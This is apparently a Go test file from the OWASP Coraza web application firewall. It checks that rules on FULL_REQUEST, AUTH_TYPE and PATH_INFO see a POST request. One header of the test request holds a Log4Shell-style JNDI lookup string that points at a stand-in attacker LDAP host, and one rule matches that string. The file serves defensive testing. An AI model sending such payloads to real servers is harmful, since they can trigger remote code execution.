// Copyright 2026 Juan Pablo Tosso and the OWASP Coraza contributors
// SPDX-License-Identifier: Apache-2.0

package engine

import (
	"github.com/corazawaf/coraza/v3/testing/profile"
)

var _ = profile.RegisterProfile(profile.Profile{
	Meta: profile.Meta{
		Author:      "coraza",
		Description: "Rules on FULL_REQUEST, AUTH_TYPE and PATH_INFO see the request",
		Enabled:     true,
		Name:        "request_derived_variables.yaml",
	},
	Tests: []profile.Test{
		{
			Title: "request_derived_variables",
			Stages: []profile.Stage{
				{
					Stage: profile.SubStage{
						Input: profile.StageInput{
							Method: "POST",
							URI:    "/index.php/admin",
							Headers: map[string]string{
								"Host":          "localhost",
								"Authorization": "Basic dXNlcjpwYXNz",
								"Content-Type":  "text/plain",
								"X-Api-Version": "${jndi:ldap://attacker.example/a}",
							},
							Data: "body-marker",
						},
						Output: profile.ExpectedOutput{
							TriggeredRules: []int{
								920201,
								920202,
								920203,
								920204,
								920205,
								920206,
								920207,
								920208,
								920209,
							},
						},
					},
				},
			},
		},
	},
	Rules: `
SecRuleEngine On
SecRequestBodyAccess On

SecRule FULL_REQUEST "@contains X-Api-Version: ${jndi:" "id:920201,phase:2,pass,log"
SecRule FULL_REQUEST "@endsWith body-marker" "id:920202,phase:2,pass,log"
SecRule AUTH_TYPE "@streq Basic" "id:920203,phase:2,pass,log"
SecRule AUTH_TYPE "!@streq Bearer" "id:920204,phase:2,pass,log"
SecRule PATH_INFO "@endsWith /admin" "id:920205,phase:2,pass,log"
SecRule FULL_REQUEST "@contains Authorization: Basic" "id:920206,phase:2,pass,log"
# ModSecurity v2 layout: the request line and a blank line, the header
# lines, one blank line, then the body.
SecRule FULL_REQUEST "@rx ^POST /index\.php/admin HTTP/1\.1\n\n[^\n]" "id:920207,phase:2,pass,log"
SecRule FULL_REQUEST "@eq %{FULL_REQUEST_LENGTH}" "id:920208,phase:2,pass,log,t:length"
SecRule FULL_REQUEST "@rx [^\n]\n\nbody-marker$" "id:920209,phase:2,pass,log"
`,
})
